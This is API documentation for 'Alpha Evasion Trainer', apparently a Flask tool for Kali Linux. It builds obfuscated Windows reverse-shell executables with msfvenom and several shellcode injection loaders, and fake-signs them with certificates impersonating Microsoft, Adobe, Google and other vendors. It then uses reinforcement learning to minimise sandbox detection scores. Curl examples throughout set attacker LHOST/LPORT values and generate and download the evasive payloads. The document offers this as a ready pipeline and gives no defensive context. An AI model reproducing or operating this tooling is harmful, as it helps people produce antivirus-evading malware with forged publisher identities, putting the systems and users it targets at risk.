# Alpha Evasion Trainer — API Documentation

> **Platform:** Kali Linux  
> **Runtime:** Python 3.10+, Flask 3.x  
> **Base URL:** `http://<host>:5000`

---

## Table of Contents

1. [Setup & Installation](#setup--installation)
2. [Authentication](#authentication)
3. [Configuration Endpoints](#configuration-endpoints)
4. [Metadata Endpoints](#metadata-endpoints)
5. [Payload Generation Endpoints](#payload-generation-endpoints)
6. [Sandbox Analysis Endpoints](#sandbox-analysis-endpoints)
7. [Training Endpoints](#training-endpoints)
8. [Model Management Endpoints](#model-management-endpoints)
9. [Prediction Endpoints](#prediction-endpoints)
10. [Error Handling](#error-handling)
11. [Full Workflow Example](#full-workflow-example)

---

## Setup & Installation

### 1. Install dependencies

```bash
pip install -r requirements.txt
```

### 2. Configure environment

```bash
cp .env.example .env
# Edit .env with your LHOST, LPORT, LITTERBOX_API
export $(cat .env | xargs)
```

### 3. Start the API server

```bash
python app.py
```

Or with inline env variables:

```bash
LHOST=10.1.93.37 LPORT=4444 LITTERBOX_API=http://172.16.80.128:1337 python app.py
```

### Prerequisites (system tools)

- `msfvenom` (Metasploit Framework)
- `x86_64-w64-mingw32-g++` (MinGW cross-compiler)
- `openssl`
- `osslsigncode`
- [LitterBox](https://github.com/BlackSnufkin/LitterBox) running on a Windows VM

---

## Authentication

No authentication is required in the current version. Deploy behind a firewall or VPN.

---

## Configuration Endpoints

### `GET /`

Health check and endpoint index.

**Response:**
```json
{
  "success": true,
  "service": "Alpha Evasion Trainer API",
  "version": "2.0.0",
  "lhost": "10.1.93.37",
  "lport": 4444,
  "litterbox_api": "http://172.16.80.128:1337",
  "endpoints": ["..."]
}
```

---

### `GET /config`

Return the current runtime configuration.

**Response:**
```json
{
  "success": true,
  "lhost": "10.1.93.37",
  "lport": 4444,
  "litterbox_api": "http://172.16.80.128:1337",
  "episodes": 7,
  "max_steps": 30,
  "exploration_rate": 0.3,
  "learning_rate": 0.1,
  "loaders": ["mokingjay", "apc", "earlybird", "original", "classic_code_injection_api_obfuscation"],
  "certificates": ["microsoft", "adobe", "apple", "oracle", "google", "mozilla", "intel", "ibm"]
}
```

---

### `POST /config`

Update any runtime configuration value **without restarting the server**.

**Request body (JSON, all fields optional):**

| Field | Type | Description |
|---|---|---|
| `lhost` | string | Attacker IP for reverse shell |
| `lport` | integer | Attacker listener port |
| `litterbox_api` | string | LitterBox base URL |
| `episodes` | integer | Number of RL training episodes |
| `max_steps` | integer | Max steps per episode |
| `exploration_rate` | float | Initial epsilon for ε-greedy |
| `learning_rate` | float | Q-learning alpha |

**Example request:**
```bash
curl -X POST http://localhost:5000/config \
  -H "Content-Type: application/json" \
  -d '{"lhost": "10.1.0.99", "lport": 443, "episodes": 20}'
```

**Response:**
```json
{
  "success": true,
  "message": "Configuration updated",
  "updated_keys": ["lhost", "lport", "episodes"]
}
```

---

## Metadata Endpoints

### `GET /loaders`

List all available shellcode injection loaders.

**Response:**
```json
{
  "success": true,
  "count": 5,
  "loaders": ["mokingjay", "apc", "earlybird", "original", "classic_code_injection_api_obfuscation"]
}
```

---

### `GET /certificates`

List all available fake-signing certificate identities.

**Response:**
```json
{
  "success": true,
  "count": 8,
  "certificates": {
    "microsoft": {"name": "Microsoft Corporation", "url": "https://www.microsoft.com", "exe": "office.exe"},
    "adobe": {"name": "Adobe Systems Incorporated", "url": "https://www.adobe.com", "exe": "adobe.exe"}
  }
}
```

---

## Payload Generation Endpoints

### `POST /payload/generate`

Generate a single obfuscated, fake-signed Windows EXE payload **synchronously**.

**Request body (JSON):**

| Field | Type | Required | Description |
|---|---|---|---|
| `loader` | string | ✅ | One of the values from `GET /loaders` |
| `cert` | string | ❌ | One of the values from `GET /certificates`; random if omitted |
| `xor_key` | integer | ❌ | XOR obfuscation key 1–254; random if omitted |

**Example request:**
```bash
curl -X POST http://localhost:5000/payload/generate \
  -H "Content-Type: application/json" \
  -d '{"loader": "mokingjay", "cert": "microsoft", "xor_key": 42}'
```

**Response `201`:**
```json
{
  "success": true,
  "filename": "payload_mokingjay_microsoft_2a_a1b2c3d4.exe",
  "path": "/path/to/project/outputs/generated_payloads/payload_mokingjay_microsoft_2a_a1b2c3d4.exe",
  "size_bytes": 204800,
  "loader": "mokingjay",
  "cert": "microsoft",
  "xor_key": 42,
  "hex_key": "2a",
  "download_url": "/payload/download/payload_mokingjay_microsoft_2a_a1b2c3d4.exe"
}
```

**Error `400`:**
```json
{"success": false, "error": "Unknown loader 'bad_loader'. Valid: [...]"}
```

---

### `GET /payload/list`

List all previously generated payloads.

**Response:**
```json
{
  "success": true,
  "total": 3,
  "generated": [
    {
      "filename": "payload_apc_google_1f_00aabbcc.exe",
      "size_bytes": 198144,
      "created_at": "2025-01-21T17:44:00",
      "download_url": "/payload/download/payload_apc_google_1f_00aabbcc.exe"
    }
  ],
  "best_payloads": [
    {
      "filename": "best_payload_15pct.exe",
      "size_bytes": 204800,
      "created_at": "2025-01-21T18:00:00",
      "download_url": "/payload/download/best_payload_15pct.exe?dir=best"
    }
  ]
}
```

---

### `GET /payload/download/<filename>`

Download a generated EXE payload as a file attachment.

**Example:**
```bash
curl -O http://localhost:5000/payload/download/payload_mokingjay_microsoft_2a_a1b2c3d4.exe
```

**Returns:** Binary EXE file stream (`Content-Disposition: attachment`).

**Error `404`:**
```json
{"success": false, "error": "File 'x.exe' not found"}
```

---

### `DELETE /payload/<filename>`

Delete a generated payload from disk.

**Example:**
```bash
curl -X DELETE http://localhost:5000/payload/payload_mokingjay_microsoft_2a_a1b2c3d4.exe
```

**Response:**
```json
{"success": true, "message": "Deleted 'payload_mokingjay_microsoft_2a_a1b2c3d4.exe'"}
```

---

## Sandbox Analysis Endpoints

### `POST /sandbox/analyze`

Submit a generated payload to LitterBox for static + dynamic analysis.

> **Prerequisite:** LitterBox must be running and reachable at `LITTERBOX_API`.

**Request body (JSON):**

| Field | Type | Required | Description |
|---|---|---|---|
| `filename` | string | ✅ | Filename from `GET /payload/list` |

**Example request:**
```bash
curl -X POST http://localhost:5000/sandbox/analyze \
  -H "Content-Type: application/json" \
  -d '{"filename": "payload_mokingjay_microsoft_2a_a1b2c3d4.exe"}'
```

**Response:**
```json
{
  "success": true,
  "filename": "payload_mokingjay_microsoft_2a_a1b2c3d4.exe",
  "detection_score": 23,
  "evaded": true
}
```

> `detection_score`: 0 = fully evaded, 100 = fully detected.  
> `evaded`: `true` if score < 50.

---

## Training Endpoints

### `POST /train/start`

Start an RL training session **in the background**. Returns immediately.

**Request body (JSON, optional):**

| Field | Type | Description |
|---|---|---|
| `episodes` | integer | Number of episodes (default: `config.EPISODES`); max 1000 |

**Example request:**
```bash
curl -X POST http://localhost:5000/train/start \
  -H "Content-Type: application/json" \
  -d '{"episodes": 50}'
```

**Response `202`:**
```json
{
  "success": true,
  "job_id": "a1b2c3d4e5f6",
  "episodes": 50,
  "status_url": "/train/status/a1b2c3d4e5f6",
  "message": "Training started in background"
}
```

---

### `GET /train/status/<job_id>`

Poll the status of a background training job.

**Example:**
```bash
curl http://localhost:5000/train/status/a1b2c3d4e5f6
```

**Response (running):**
```json
{
  "success": true,
  "job_id": "a1b2c3d4e5f6",
  "status": "running",
  "started_at": "2025-01-21T17:44:00",
  "result": null,
  "error": null
}
```

**Response (done):**
```json
{
  "success": true,
  "job_id": "a1b2c3d4e5f6",
  "status": "done",
  "started_at": "2025-01-21T17:44:00",
  "finished_at": "2025-01-21T17:56:00",
  "result": {
    "best_score": 12,
    "best_config": ["earlybird", "google", 88],
    "final_payload": "/path/to/outputs/best_payloads/best_payload_12pct.exe",
    "history": [{"episode": 3, "loader": "earlybird", "cert": "google", "xor_key": 88, "score": 12}]
  },
  "error": null
}
```

**Response (failed):**
```json
{
  "success": true,
  "job_id": "a1b2c3d4e5f6",
  "status": "failed",
  "error": "Subprocess failed: msfvenom not found"
}
```

---

### `GET /train/history`

Return the training history log from the last completed training run.

**Response:**
```json
{
  "success": true,
  "count": 3,
  "history": [
    {"episode": 0,  "loader": "apc",      "cert": "adobe",   "xor_key": 77,  "score": 60},
    {"episode": 5,  "loader": "earlybird", "cert": "google",  "xor_key": 188, "score": 34},
    {"episode": 11, "loader": "mokingjay", "cert": "mozilla", "xor_key": 42,  "score": 12}
  ]
}
```

---

## Model Management Endpoints

### `GET /model/list`

List all saved model checkpoints and the final trained model.

**Response:**
```json
{
  "success": true,
  "count": 4,
  "models": [
    {"filename": "checkpoint_ep0.pkl",  "size_bytes": 1024, "created_at": "2025-01-21T17:44:00"},
    {"filename": "checkpoint_ep10.pkl", "size_bytes": 4096, "created_at": "2025-01-21T17:50:00"},
    {"filename": "final_agent.pkl",     "size_bytes": 8192, "created_at": "2025-01-21T17:56:00"}
  ]
}
```

---

### `GET /model/best`

Return the best configuration and score from the final trained model.

**Response:**
```json
{
  "success": true,
  "best_score": 12,
  "best_config": {
    "loader":  "earlybird",
    "cert":    "google",
    "xor_key": 88
  },
  "epsilon": 0.71,
  "history_len": 3
}
```

**Error `404`** if no model trained yet.

---

### `POST /model/load`

Load a specific checkpoint by filename (returns its metadata; the model is not persisted to disk, only inspected).

**Request body (JSON):**

| Field | Type | Required | Description |
|---|---|---|---|
| `filename` | string | ✅ | Filename from `GET /model/list` |

**Example:**
```bash
curl -X POST http://localhost:5000/model/load \
  -H "Content-Type: application/json" \
  -d '{"filename": "checkpoint_ep10.pkl"}'
```

**Response:**
```json
{
  "success": true,
  "message": "Model 'checkpoint_ep10.pkl' loaded",
  "best_score": 34,
  "best_config": ["earlybird", "google", 88],
  "epsilon": 0.92
}
```

---

## Prediction Endpoints

### `POST /predict/best-payload`

Load the trained model, pick the highest-Q-value configuration, generate a payload, and return download info.

**Request body (JSON, optional):**

| Field | Type | Description |
|---|---|---|
| `model_filename` | string | Specific model to use (default: `final_agent.pkl`) |

**Example:**
```bash
curl -X POST http://localhost:5000/predict/best-payload \
  -H "Content-Type: application/json" \
  -d '{}'
```

**Response `201`:**
```json
{
  "success": true,
  "filename": "payload_earlybird_google_58_deadbeef.exe",
  "size_bytes": 210432,
  "loader": "earlybird",
  "cert": "google",
  "xor_key": 88,
  "q_value": 87.3,
  "download_url": "/payload/download/payload_earlybird_google_58_deadbeef.exe"
}
```

---

## Error Handling

All errors return JSON with `"success": false` and an `"error"` string.

| HTTP Code | Meaning |
|---|---|
| `400` | Bad request — missing or invalid parameters |
| `404` | Resource not found (file, job, model) |
| `405` | Method not allowed |
| `409` | Conflict — e.g., Q-table empty, model untrained |
| `500` | Internal server error — subprocess failure, IO error, etc. |

**Example error:**
```json
{"success": false, "error": "Unknown loader 'bad'. Valid: ['mokingjay', 'apc', ...]"}
```

---

## Full Workflow Example

```bash
BASE=http://localhost:5000

# 1. Set your target IP/port
curl -X POST $BASE/config \
  -H "Content-Type: application/json" \
  -d '{"lhost": "10.1.93.37", "lport": 4444}'

# 2. Start training (background)
JOB=$(curl -s -X POST $BASE/train/start \
  -H "Content-Type: application/json" \
  -d '{"episodes": 30}' | python3 -c "import sys,json; print(json.load(sys.stdin)['job_id'])")

echo "Training job: $JOB"

# 3. Poll until done
while true; do
  STATUS=$(curl -s $BASE/train/status/$JOB | python3 -c "import sys,json; print(json.load(sys.stdin)['status'])")
  echo "Status: $STATUS"
  [ "$STATUS" = "done" ] || [ "$STATUS" = "failed" ] && break
  sleep 10
done

# 4. Check best result
curl $BASE/model/best

# 5. Generate optimal payload
curl -X POST $BASE/predict/best-payload

# 6. Download it
curl -O $BASE/payload/download/payload_earlybird_google_58_deadbeef.exe

# 7. Optionally analyze via sandbox
curl -X POST $BASE/sandbox/analyze \
  -H "Content-Type: application/json" \
  -d '{"filename": "payload_earlybird_google_58_deadbeef.exe"}'
```

---

## Output Directory Layout

```
outputs/
├── generated_payloads/   # EXEs from /payload/generate and /predict/best-payload
├── best_payloads/        # Best EXE saved automatically after training
├── models/               # checkpoint_epN.pkl + final_agent.pkl
├── history/              # training_history.json
└── workdir/              # Temporary per-job compile dirs (auto-cleaned)
```

> **Note:** Nothing is written to `/tmp` or any system directory.  
> All intermediate files live under `outputs/workdir/<job_id>/` and are deleted after each payload is built.
